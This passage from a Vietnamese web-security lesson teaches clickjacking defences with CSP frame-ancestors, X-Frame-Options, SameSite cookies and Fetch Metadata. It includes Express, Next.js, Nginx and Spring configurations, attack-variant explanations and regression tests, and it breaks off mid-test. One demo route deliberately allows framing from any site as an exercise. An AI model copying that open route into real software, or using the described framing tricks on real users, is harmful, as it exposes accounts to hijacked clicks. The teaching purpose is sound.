<p>Dừng lại nhìn thật kỹ output thật phía trên: <strong>Tình huống 1, 2 và 3</strong> (chỉ đặt <code>default-src 'self'</code>, dùng <code>ALLOW-FROM</code> lỗi thời, và đặt chỉ thị trong thẻ <code>&lt;meta&gt;</code>) đều cho kết quả <code>ALLOW</code> dù trông rất giống đã bảo vệ! Trái lại, <strong>Tình huống 4</strong> là ví dụ chặn đúng và chứng minh sức mạnh kiểm tra toàn bộ chuỗi khung cha của <code>frame-ancestors</code>: dù khung cha trực tiếp là chính <code>https://app.labflow.vn</code>, chỉ cần đỉnh chuỗi là <code>https://evil.example</code> thì trình duyệt lập tức <code>BLOCK</code>.</p>

<h3>4. Phòng thủ đa lớp: cookie SameSite, Sec-Fetch-Dest và phân tách chính sách theo route</h3>
<p>Ở hệ thống chạy thật, chống Clickjacking không chỉ dựa vào một dòng header — đó là chồng 4 lớp phòng thủ bọc lẫn nhau để lớp này đỡ rủi ro của lớp kia:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · CSP frame-ancestors</span><span class="lz-v">Lá chắn chính của trình duyệt trên mọi trang HTML: mặc định luôn đặt <code>frame-ancestors 'none'</code>, chỉ mở hẹp thành <code>'self'</code> hoặc danh sách origin đối tác cụ thể trên route nhúng chỉ-đọc (read-only) tách riêng.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · X-Frame-Options</span><span class="lz-v">Lớp dự phòng cho trình duyệt cũ: ghép <code>X-Frame-Options: DENY</code> đi cùng <code>frame-ancestors 'none'</code> (hoặc <code>SAMEORIGIN</code> đi cùng <code>frame-ancestors 'self'</code>). Chỉ bỏ <code>DENY</code> ở đúng route nhúng cho đối tác ngoài.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Cookie SameSite</span><span class="lz-v">Cookie gắn cờ <code>SameSite=Lax</code> hoặc <code>SameSite=Strict</code> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>) bị trình duyệt giữ lại không gửi vào <code>&lt;iframe&gt;</code> khác site — biến trang nhạy cảm bị nhúng thành màn hình chưa đăng nhập. Nhớ điểm mù của nó: <em>không</em> đỡ được nếu cookie dùng <code>SameSite=None</code>, nếu kẻ xấu nhúng từ subdomain anh em (<code>promo.labflow.vn</code> là <em>same-site</em>!), hoặc trên các luồng không cần đăng nhập / OAuth.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · Sec-Fetch-Dest + Xác nhận mạnh</span><span class="lz-v">Kiểm tra <strong>Fetch Metadata</strong> (<em>siêu dữ liệu truy xuất</em>) ngay ở server: khi <code>Sec-Fetch-Dest</code> là <code>iframe</code>/<code>frame</code>/<code>object</code>/<code>embed</code> gọi tới trang không cho nhúng, trả thẳng <code>403</code> trước cả khi dựng HTML nhạy cảm. Với thao tác huỷ diệt (xoá tài khoản, đổi mật khẩu/email, chuyển tiền), yêu cầu nhập lại mật khẩu hoặc gõ chuỗi xác nhận để một cú bấm mù không bao giờ phá được tài khoản.</span></div>
</div>

<p>Giờ hãy chạy <strong>Demo 3</strong> (<code>chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</code>): một bộ định tuyến LabFlow đã gia cố tách riêng trang nhạy cảm mặc định (<code>/account/settings</code>) với widget lịch phòng chỉ-đọc dành cho đối tác (<code>/embed/room-schedule</code>) — đồng thời cố ý chừa một dòng <code>// TODO</code> trên <code>/embed/internal-preview</code> để bạn tự tay sửa ở mục Thực hành!</p>
<pre><code class="language-javascript"><span class="tok-comment">// Lưu tại chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</span>
<span class="tok-comment">// Chạy: node chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</span>

import { pathToFileURL } from 'node:url';
import { evaluateFramingDecision } from './02-xfo-vs-frame-ancestors.mjs';

const FRAMED_DESTINATIONS = new Set(['iframe', 'frame', 'object', 'embed']);

export function createFramingHardenedLabFlowApp({
  origin = 'https://app.labflow.vn',
  allowedEmbedPartners = ['https://portal.fpt.edu.vn'],
} = {}) {
  const partnerList = allowedEmbedPartners.join(' ');

  function handleRequest({ method = 'GET', path = '/', headers = {} }) {
    const norm = {};
    for (const [k, v] of Object.entries(headers)) norm[k.toLowerCase()] = String(v);

    const fetchDest = (norm['sec-fetch-dest'] || '').toLowerCase();
    const fetchSite = (norm['sec-fetch-site'] || '').toLowerCase();
    const isFramedRequest = FRAMED_DESTINATIONS.has(fetchDest);

    <span class="tok-comment">// Tuyến 1: Widget lịch phòng công khai, chỉ-đọc, được duyệt nhúng trên cổng đối tác</span>
    if (method === 'GET' &amp;&amp; path === '/embed/room-schedule') {
      return {
        status: 200,
        headers: {
          'Content-Type': 'text/html; charset=utf-8',
          'Content-Security-Policy':
            "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' " + partnerList,
          'X-Content-Type-Options': 'nosniff',
        },
        body: { widget: 'room-schedule', readOnly: true, roomsFree: ['B301', 'B305'] },
      };
    }

    <span class="tok-comment">// Tuyến 2: Trang xem trước nội bộ (CHỈ dùng trong bảng điều khiển LabFlow)</span>
    <span class="tok-comment">// TODO (Thực hành): siết frame-ancestors * -&gt; 'self', thêm X-Frame-Options: SAMEORIGIN,</span>
    <span class="tok-comment">// và chặn Sec-Fetch-Dest: iframe khác nguồn gốc!</span>
    if (method === 'GET' &amp;&amp; path === '/embed/internal-preview') {
      return {
        status: 200,
        headers: {
          'Content-Type': 'text/html; charset=utf-8',
          'Content-Security-Policy': "default-src 'self'; frame-ancestors *",
        },
        body: { preview: 'lab-floorplan', internalOnly: true },
      };
    }

    <span class="tok-comment">// Chính sách mặc định cho MỌI trang nhạy cảm và tuyến API</span>
    const defaultHeaders = {
      'Content-Type': 'text/html; charset=utf-8',
      'Content-Security-Policy':
        "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'",
      'X-Frame-Options': 'DENY',
      'Set-Cookie': '__Host-sid=demo-session; HttpOnly; Secure; Path=/; SameSite=Lax',
      'X-Content-Type-Options': 'nosniff',
    };

    <span class="tok-comment">// Tầng 4: Fetch Metadata phía server chặn sớm request tải vào iframe</span>
    if (isFramedRequest &amp;&amp; fetchSite &amp;&amp; fetchSite !== 'none') {
      return {
        status: 403,
        headers: defaultHeaders,
        body: { error: 'FRAMING_NOT_ALLOWED', secFetchDest: fetchDest, secFetchSite: fetchSite },
      };
    }

    if (method === 'GET' &amp;&amp; path === '/account/settings') {
      return {
        status: 200,
        headers: defaultHeaders,
        body: { page: 'account-settings', sensitiveActions: ['change-email', 'delete-booking'] },
      };
    }

    return { status: 404, headers: defaultHeaders, body: { error: 'NOT_FOUND' } };
  }

  return { origin, handleRequest };
}

<span class="tok-comment">// Chỉ chạy 4 kịch bản khi thực thi trực tiếp (chạy đúng cả macOS, Linux và Windows)</span>
if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  <span class="tok-comment">// ... chạy 4 kịch bản A–D in ra bên dưới (bản đầy đủ ở chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs)</span>
}</code></pre>
<p>Output thật khi chạy <code>node chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</code>:</p>
<div class="out">A. Evil site frames /account/settings (with Sec-Fetch-Dest: iframe)
  HTTP status     : 403
  CSP header      : default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
  XFO header      : DENY
  Browser verdict : BLOCK (CSP frame-ancestors 'none')

B. Approved partner frames /embed/room-schedule
  HTTP status     : 200
  CSP header      : default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn
  XFO header      : (none)
  Browser verdict : ALLOW (CSP frame-ancestors (all ancestors matched))

C. Unapproved site frames /embed/room-schedule
  HTTP status     : 200
  CSP header      : default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn
  XFO header      : (none)
  Browser verdict : BLOCK (CSP frame-ancestors (rejected ancestor https://fake-fpt.example))

D. Nested attack: evil -&gt; portal.fpt.edu.vn -&gt; /embed/room-schedule
  HTTP status     : 200
  CSP header      : default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn
  XFO header      : (none)
  Browser verdict : BLOCK (CSP frame-ancestors (rejected ancestor https://free-voucher.example))</div>

<p><strong>Muốn tự tay bấm thử cái bẫy iframe tàng hình ngay trên Chrome hoặc Edge?</strong> Bài đã chuẩn bị sẵn một bản lab cục bộ 2 server tại <code>chay/sec-5-3-clickjacking/05-lab-trinh-duyet-cuc-bo.mjs</code> (đoạn chạy trực quan trên trình duyệt máy bạn — không gắn <code>.out</code> trong bài vì kết quả hiện trực tiếp trên cửa sổ Chrome). Bạn chỉ cần chạy trên máy Mac hoặc Windows, mở <code>http://127.0.0.1:18554</code>, kéo thanh trượt độ mờ để nhìn nút đỏ của LabFlow hiện ra ngay trên nút xanh "Nhận voucher", bấm một cái thấy terminal in <code>DELETED by click!</code>, rồi bật <code>HARDENED=1</code> tải lại trang để thấy Chrome chặn thẳng khung nhúng và báo lỗi CSP trong DevTools Console:</p>
<pre><code class="language-bash"><span class="tok-comment"># Bước 1: Mở LabFlow bản lỗi (cổng 18553) + trang mồi voucher (cổng 18554) trên 127.0.0.1</span>
node chay/sec-5-3-clickjacking/05-lab-trinh-duyet-cuc-bo.mjs
<span class="tok-comment"># Mở http://127.0.0.1:18554 trên Chrome/Edge, kéo thanh độ mờ, bấm thử rồi nhấn Ctrl+C</span>

<span class="tok-comment"># Bước 2: Bật CSP frame-ancestors 'none' + X-Frame-Options: DENY rồi tải lại trang 18554</span>
HARDENED=1 node chay/sec-5-3-clickjacking/05-lab-trinh-duyet-cuc-bo.mjs
<span class="tok-comment"># Trên Windows PowerShell: $env:HARDENED="1"; node chay/sec-5-3-clickjacking/05-lab-trinh-duyet-cuc-bo.mjs</span></code></pre>

<h3>5. Cấu hình thực chiến trên Express, Next.js, Nginx — và Bên Spring Boot (Java)</h3>
<p>Vì hệ thống VPS thật của bạn chạy bộ <strong>Next.js + Express + Nginx</strong> (và bạn đang học thêm <strong>Spring Boot</strong>), hãy xem đúng cấu hình chống nhúng khung ở cả bốn nơi. Các đoạn dưới đây là mã minh hoạ production (không chạy trực tiếp trong bài; cùng hành vi header đã kiểm chứng ở Demo 3 phía trên).</p>

<h4>Node.js / Express + Helmet, Next.js và Nginx</h4>
<pre><code class="language-javascript"><span class="tok-comment">// 1) Express + helmet (middleware Node.js khuyên dùng — đoạn minh hoạ)</span>
import express from 'express';
import helmet from 'helmet';

const app = express();

<span class="tok-comment">// Mặc định toàn cục: cấm MỌI nhúng khung ở khắp nơi</span>
app.use(helmet({
  frameguard: { action: 'deny' }, <span class="tok-comment">// X-Frame-Options: DENY</span>
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      objectSrc: ["'none'"],
      baseUri: ["'none'"],
      frameAncestors: ["'none'"],
    },
  },
}));

<span class="tok-comment">// Ngoại lệ tường minh CHỈ dành cho một widget lịch phòng chỉ-đọc cho đối tác</span>
app.get('/embed/room-schedule', (req, res) =&gt; {
  res.removeHeader('X-Frame-Options');
  res.setHeader(
    'Content-Security-Policy',
    "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn"
  );
  res.send('&lt;h1&gt;Lịch phòng trống (Chỉ đọc)&lt;/h1&gt;');
});</code></pre>

<pre><code class="language-javascript"><span class="tok-comment">// 2) Next.js (next.config.mjs — đoạn minh hoạ)</span>
<span class="tok-comment">// Lưu ý: Khác với Express (có res.removeHeader), Next.js headers() không có hàm xoá header và sẽ gộp</span>
<span class="tok-comment">// mọi luật khớp. Phải loại trừ /embed/room-schedule khỏi luật mặc định để không gửi kèm X-Frame-Options: DENY.</span>
const nextConfig = {
  async headers() {
    return [
      {
        source: '/((?!embed/room-schedule).*)',
        headers: [
          { key: 'X-Frame-Options', value: 'DENY' },
          {
            key: 'Content-Security-Policy',
            value: "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'",
          },
        ],
      },
      {
        <span class="tok-comment">// Luật riêng cho đúng trang nhúng chỉ-đọc của đối tác (không gửi X-Frame-Options: DENY)</span>
        source: '/embed/room-schedule',
        headers: [
          {
            key: 'Content-Security-Policy',
            value: "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn",
          },
        ],
      },
    ];
  },
};
export default nextConfig;</code></pre>

<pre><code class="language-text"><span class="tok-comment"># 3) Nginx reverse proxy (đoạn minh hoạ — chú ý "http2 on;" cho Nginx &gt;= 1.25.1 và từ khoá "always"!)</span>
server {
    listen 443 ssl;
    http2 on; # Nginx &gt;= 1.25.1 (thay cho cú pháp cũ "listen 443 ssl http2;" đã bị deprecated)
    server_name app.labflow.vn;

    # Từ khoá "always" đảm bảo header chống nhúng khung VẪN được gửi cả ở trang lỗi 401/403/404/500
    add_header X-Frame-Options "DENY" always;
    add_header Content-Security-Policy "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'" always;

    location / {
        proxy_pass http://127.0.0.1:3000;
    }
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — kế thừa <code>add_header</code> trong Nginx và đụng độ header giữa Nginx với Express/Next.js.</strong> Có hai lỗi thực chiến trên VPS hay gặp liên tục: (1) Trong Nginx, nếu một khối con <code>location /api/ { add_header Cache-Control "no-store"; }</code> tự khai báo <em>bất kỳ</em> dòng <code>add_header</code> nào, Nginx sẽ âm thầm <strong>xoá sạch mọi <code>add_header</code> kế thừa từ khối <code>server</code> cha</strong> — khiến tuyến đó bỗng mất trắng <code>X-Frame-Options</code> lẫn CSP! (2) Nếu cả Nginx và Express đều gửi riêng một header <code>Content-Security-Policy</code>, trình duyệt sẽ áp dụng <em>phần giao</em> (chặt nhất trong cả hai), làm gãy luôn widget nhúng đối tác nếu Nginx vẫn ép <code>frame-ancestors 'none'</code>. Hãy chốt <strong>đúng một chủ sở hữu</strong> header cho từng tuyến (thường là app khi các tuyến có luật khác nhau, hoặc Nginx dùng tệp chung <code>include security-headers.conf;</code>) và luôn kiểm lại bằng <code>curl -I</code>.</p></div>

<h4>Bên Spring Boot (Java — Spring Security 6)</h4>
<p>Tin vui khi bạn viết backend bằng Spring Boot 3 / Spring Security 6: <strong>Spring Security mặc định đã tự gửi <code>X-Frame-Options: DENY</code> trên mọi response ngay khi mới cài!</strong> Tuy nhiên, nó <em>không</em> tự đặt CSP <code>frame-ancestors</code> giúp bạn, và rất nhiều sinh viên khi bật H2 database console ở môi trường dev đã chép bừa <code>.frameOptions(frame -&gt; frame.disable())</code> rồi đẩy thẳng lên production làm mở toang lỗ hổng. Dưới đây là cách cấu hình sạch chuẩn Spring Security 6 (đoạn mã Java minh hoạ — không chạy trực tiếp trong bài):</p>
<p><em>Giải thích cú pháp Java nhanh:</em> chú thích (<em>annotation</em>) <code>@Configuration</code> đánh dấu lớp chứa cấu hình bean của Spring; <code>@Bean</code> đăng ký đối tượng <code>SecurityFilterChain</code> trả về vào Spring; <code>@Order(1)</code> bảo Spring ưu tiên kiểm chuỗi lọc cho <code>/embed/room-schedule</code> <em>trước</em> chuỗi mặc định; còn <code>headers -&gt; headers.frameOptions(...)</code> là biểu thức <em>lambda</em> (hàm rút gọn) cấu hình chuỗi DSL của Spring Security.</p>
<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Spring Security 6 — tách riêng chuỗi nhúng đối tác và chuỗi mặc định (minh hoạ)</span>
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.core.annotation.Order;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.web.SecurityFilterChain;

@Configuration
public class FramingSecurityConfig {

    @Bean
    @Order(1)
    public SecurityFilterChain partnerEmbedChain(HttpSecurity http) throws Exception {
        http
            .securityMatcher("/embed/room-schedule")
            .authorizeHttpRequests(auth -&gt; auth.anyRequest().permitAll())
            .headers(headers -&gt; headers
                .frameOptions(frame -&gt; frame.disable()) <span class="tok-comment">// Tránh xung đột XFO trên widget chỉ-đọc dành riêng cho đối tác</span>
                .contentSecurityPolicy(csp -&gt; csp
                    .policyDirectives("default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn")
                )
            );
        return http.build();
    }

    @Bean
    @Order(2)
    public SecurityFilterChain defaultChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -&gt; auth.anyRequest().authenticated())
            .headers(headers -&gt; headers
                .frameOptions(frame -&gt; frame.deny()) <span class="tok-comment">// X-Frame-Options: DENY (cũng là mặc định)</span>
                .contentSecurityPolicy(csp -&gt; csp
                    .policyDirectives("default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'")
                )
            );
        return http.build();
    }
}</code></pre>
<p>Lưu ý nhỏ nhưng cực đáng giá: nếu bạn chỉ cần nhúng khung nội bộ cùng nguồn gốc (như H2 console lúc code hoặc khung xem trước PDF nội bộ), hãy dùng <code>frame.sameOrigin()</code> đi cặp với <code>frame-ancestors 'self'</code> — và luôn bọc H2 console trong <code>@Profile("dev")</code> để tuyệt đối không bật trên production!</p>

<h3>6. Góc kẻ xấu: các sự cố Clickjacking lịch sử, biến thể nâng cao, cách phát hiện và bản đồ Chương 5</h3>
<p>Clickjacking không phải lý thuyết trên giấy — nó từng gây ra những sự cố bảo mật nổi tiếng làm thay đổi hẳn kiến trúc trình duyệt hiện đại:</p>
<ul>
  <li><strong>Năm 2008 — Khai sinh thuật ngữ "Clickjacking" &amp; lỗ hổng Adobe Flash Player (CVE-2008-4503):</strong> Hai nhà nghiên cứu bảo mật <strong>Robert Hansen</strong> và <strong>Jeremiah Grossman</strong> đặt tên cho kiểu tấn công này là "clickjacking" vào năm 2008 và trình diễn cách chồng khung tàng hình lên bảng Settings Manager của Adobe Flash Player để lừa người dùng âm thầm cấp quyền bật <strong>webcam và micro</strong> cho trang web độc hại. Adobe phải tung bản vá khẩn vào tháng 10/2008, còn các hãng trình duyệt nhanh chóng cho ra đời header <code>X-Frame-Options</code> (đầu tiên là Microsoft trên Internet Explorer 8).</li>
  <li><strong>Tháng 2/2009 — Sâu Twitter "Don't Click" (tweetbomb):</strong> Một trang web chọc phá đặt nút to đùng ghi <em>"Don't Click"</em> ngay dưới một thẻ iframe tàng hình tải trang đăng tweet của Twitter có điền sẵn nội dung link mồi qua tham số URL. Mọi người dùng đang đăng nhập Twitter tò mò bấm vào nút đều vô tình tự đăng đúng dòng tweet spam đó lên tường mình, khiến sâu lan truyền khắp Twitter. Ban đầu Twitter chặn bằng đoạn JS frame-busting (về sau bị vượt qua bằng thuộc tính <code>sandbox</code> của iframe) — bài học kinh điển rằng chống nhúng khung bắt buộc phải đặt ở HTTP response header chứ không thể trông chờ vào JS phía client.</li>
  <li><strong>Năm 2010 — Làn sóng "Likejacking" trên Facebook:</strong> Kẻ phát tán spam giấu nút "Like" Facebook trong suốt dưới nút bấm phát video giả và tiêu đề giật gân. Chỉ một cú bấm "xem video", tài khoản nạn nhân đã âm thầm nhấn Like và đẩy link rác sang bảng tin của bạn bè.</li>
</ul>

<div class="note-ct"><strong>Bài học từ một dự án sinh viên thật (14/11/2026):</strong> Trong lúc soạn khoá Object Storage và tái hiện trên môi trường MinIO lab (chưa ghi nhận khai thác trên production), backend của một dự án sinh viên thật bị phát hiện ký URL tải tệp lên R2 theo đúng <code>Content-Type</code> do client tự khai — cho phép tải tệp HTML/SVG chủ động lên chung tên miền media. Vì sao bài học đó lại liên quan trực tiếp tới bài Clickjacking này? Hãy phân biệt rõ hai ranh giới: tệp HTML/SVG chủ động đặt <strong>đúng cùng host (same-origin)</strong> sẽ vượt được <code>X-Frame-Options: SAMEORIGIN</code> (và <code>frame-ancestors 'self'</code>); còn nếu đặt trên <strong>subdomain anh em (same-site)</strong> thì vượt được cookie <code>SameSite=Lax</code> (dù vẫn khác origin nên <code>SAMEORIGIN</code> vẫn chặn). Đặt <code>CSP: frame-ancestors 'none'</code> (đi cặp <code>X-Frame-Options: DENY</code>) trên các trang nhạy cảm chặn được <strong>cả hai</strong> — vì <code>'none'</code> cấm mọi khung cha, kể cả chính origin của bạn lẫn mọi subdomain anh em. Hạ mọi kiểu tải lên lạ về <code>application/octet-stream</code> (và phục vụ tệp người dùng từ tên miền hộp cát tách riêng) giúp chặn cả XSS lẫn bàn đạp nhúng khung cùng origin/same-site.</div>

<h4>Các biến thể Clickjacking nâng cao mà phỏng vấn hay hỏi</h4>
<ol>
  <li><strong>Clickjacking điền sẵn form qua URL + 1 cú bấm:</strong> Nếu trang hồ sơ đọc tham số <code>?email=hacker@evil.example</code> từ URL rồi điền sẵn vào ô email, kẻ xấu chỉ cần dụ nạn nhân <em>bấm đúng 1 cái</em> vào nút "Lưu" là chiếm được tài khoản. Tuyệt đối không điền sẵn các trường bảo mật nhạy cảm từ tham số URL chưa tin cậy.</li>
  <li><strong>Clickjacking nhiều bước (Multi-step Clickjacking):</strong> Một hộp thoại hỏi "Bạn có chắc không?" chưa đủ bất khả xâm phạm — kẻ xấu làm một mini-game ("Bấm vào 3 đồng xu đang di chuyển!") rồi dịch chuyển chiếc iframe tàng hình giữa các lần bấm để cú bấm 1 trúng "Xoá tài khoản" và cú bấm 2 trúng "Có, xác nhận". Xác nhận thật sự cho thao tác huỷ diệt phải đòi nhập lại mật khẩu, mã MFA hoặc gõ tay chuỗi xác nhận.</li>
  <li><strong>Kết hợp Clickjacking + Self-XSS (XSS tự kích hoạt):</strong> Nhớ lại Self-XSS (lỗi XSS chỉ nổ nếu chính nạn nhân tự gõ hoặc dán payload vào ô tìm kiếm/tiểu sử của mình)? Đứng một mình, Self-XSS ít nguy hiểm. Nhưng khi ghép với Clickjacking (<strong>drag-and-drop jacking</strong> — <em>cướp thao tác kéo-thả</em> — hoặc <strong>paste-jacking</strong> — <em>cướp thao tác dán</em>), kẻ xấu lừa nạn nhân kéo một mảnh ghép giả hoặc dán chữ thẳng vào ô có lỗi nằm trong iframe ẩn — nâng cấp một lỗi Self-XSS vô hại thành chiếm toàn bộ tài khoản!</li>
  <li><strong>Clickjacking màn hình cấp quyền OAuth:</strong> Nếu trang xác nhận quyền OAuth (<code>/oauth/authorize</code>) quên đặt <code>frame-ancestors 'none'</code>, kẻ xấu chồng khung ẩn lên nút "Cho phép truy cập" và lừa người đang đăng nhập âm thầm trao toàn bộ quyền API cho ứng dụng của kẻ xấu!</li>
  <li><strong>Double-Clickjacking (cướp cú bấm đúp theo thời điểm — Paulos Yibelo, cuối 2024):</strong> Do nhà nghiên cứu bảo mật <strong>Paulos Yibelo</strong> công bố vào cuối năm 2024, biến thể này hoàn toàn <em>không</em> dùng thẻ <code>&lt;iframe&gt;</code> — đồng nghĩa <strong><code>CSP: frame-ancestors 'none'</code> và <code>X-Frame-Options: DENY</code> không thể chặn được nó</strong>! Thay vào đó, kẻ xấu mở trang thật ở cửa sổ nền bằng <code>window.open</code>, dụ nạn nhân bấm đúp (double-click) vào nút mồi ở cửa sổ trên, rồi lập tức đóng/ẩn cửa sổ mồi ngay sau cú bấm 1 để cú bấm 2 rơi thẳng vào nút thật vừa lộ ra bên dưới. Vì header chống nhúng khung không đỡ nổi biến thể này, các thao tác trọng yếu (cấp quyền OAuth, đổi mật khẩu/email, xoá tài khoản) bắt buộc phải yêu cầu xác nhận lại hoặc xác thực lại (nhập mật khẩu/MFA) chứ không để một cú bấm trần thực thi ngay (kết hợp độ trễ kích hoạt ngắn khi cửa sổ vừa nhận focus).</li>
</ol>
<p><strong>Sơ đồ 3 bước của Double-Clickjacking (Paulos Yibelo, cuối 2024):</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Cửa sổ mồi nằm phía trên</span><span class="lz-d">Trang độc mở trang thật (ví dụ màn hình cấp quyền OAuth) ở cửa sổ nền bằng <code>window.open</code>, rồi đặt nút "Bấm đúp để tiếp tục" ở cửa sổ trên trùng khít toạ độ.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Tráo sang trang thật ở cú bấm 1</span><span class="lz-d">Ngay khi nạn nhân thực hiện cú bấm đầu tiên (<code>mousedown</code>/<code>click</code>), cửa sổ mồi lập tức đóng lại hoặc dạt đi để lộ nút thật bên dưới.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Cú bấm 2 rơi vào nút thật</span><span class="lz-d">Chỉ trong vài trăm mili-giây nạn nhân không kịp dừng tay, cú bấm thứ hai rơi thẳng vào nút nhạy cảm trên trang thật — lọt qua cả <code>frame-ancestors 'none'</code> vì không hề dùng iframe.</span></div>
</div>

<h4>Cách phát hiện và kiểm thử Clickjacking (thủ công + công cụ)</h4>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Soi HTTP header bằng curl</span><span class="lz-d">Chạy <code>curl -I</code> lên mọi trang HTML, trang đăng nhập, màn hình cấp quyền OAuth và trang lỗi <code>4xx</code>/<code>5xx</code>. Kiểm đủ cả <code>Content-Security-Policy: frame-ancestors</code> lẫn <code>X-Frame-Options</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Thử trực quan bằng PoC</span><span class="lz-d">Nhúng thử route mục tiêu vào iframe cục bộ (như <code>05-lab-trinh-duyet-cuc-bo.mjs</code>) hoặc dùng <strong>Burp Suite Clickbandit</strong> để tự sinh PoC bấm nhiều bước ngay trên môi trường thử nghiệm của bạn.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Thử vượt chốt &amp; tuyến đặc biệt</span><span class="lz-d">Thử <code>sandbox="allow-forms"</code> với mọi đoạn JS frame-buster, thử chuỗi iframe lồng nhau trên route nhúng đối tác, và kiểm xem cookie <code>SameSite=None</code> hay subdomain anh em có làm hở phiên không.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Tự động hoá trong CI &amp; DAST</span><span class="lz-d">Viết test hồi quy header bằng <code>node:test</code> (Demo 4 dưới đây) và chạy quét <strong>OWASP ZAP</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>) — công cụ này tự động báo cảnh báo nếu thiếu header chống Clickjacking.</span></div>
</div>

<h4>Vị trí của Clickjacking trong bức tranh Chương 5</h4>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">5.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">CSRF và SameSite</a></div><div class="lz-nsub">Chặn request giả mạo liên trang gửi âm thầm ở nền.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Cấu hình CORS sai</a></div><div class="lz-nsub">Chặn JavaScript khác nguồn gốc đọc trộm dữ liệu phản hồi API.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.3</span><div class="lz-nbody"><div class="lz-ntitle">Clickjacking và nhúng khung (bạn đang ở đây)</div><div class="lz-nsub">Chặn trang độc nhúng giao diện thật vào khung tàng hình để cướp cú bấm chuột.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Checklist header bảo mật</a></div><div class="lz-nsub">Hoàn thiện bộ giáp header trình duyệt: HSTS, <code>nosniff</code>, <code>Referrer-Policy</code> và cách kiểm bằng <code>curl</code>.</div></div></div>
</div>

<h3>7. Khoá chặt bằng bộ test hồi quy chống Clickjacking tự động</h3>
<p>Đừng bao giờ chỉ kiểm tra bằng mắt một lần rồi quên — chỉ một lần sửa tệp cấu hình Nginx hay refactor Spring Security bất cẩn là <code>frame-ancestors</code> có thể biến mất trong im lặng. Hãy chạy <strong>Demo 4</strong> (<code>chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code>) bằng bộ chạy test có sẵn của Node (<code>node --test</code>) để khoá chặt cả 7 quy tắc trong CI:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Lưu tại chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</span>
<span class="tok-comment">// Chạy: node --test chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import { evaluateFramingDecision } from './02-xfo-vs-frame-ancestors.mjs';
import { createFramingHardenedLabFlowApp } from './03-phong-thu-da-lop-clickjacking.mjs';

const app = createFramingHardenedLabFlowApp({
  origin: 'https://app.labflow.vn',
  allowedEmbedPartners: ['https://portal.fpt.edu.vn'],
});

test('1. Sensitive page sends both CSP frame-ancestors none and X-Frame-Options DENY', () =&gt; {
  const res = app.handleRequest({ method: 'GET', path: '/account/settings' });
  assert.equal(res.status, 200);
  assert.match(res.headers['Content-Security-Policy'], /frame-ancestors 'none'/);
  assert.equal(res.headers['X-Frame-Options'], 'DENY');
  assert.match(res.headers['Set-Cookie'], /SameSite=Lax/);
});

test('2. Cross-site iframe request to /account/settings is blocked by server Fetch Metadata and browser CSP', () =&gt; {
  const res = app.handleRequest({
    method: 'GET',
    path: '/account/settings',
    headers: { 'Sec-Fetch-Dest': 'iframe', 'Sec-Fetch-Site': 'cross-site' },
  });
  assert.equal(res.status, 403);
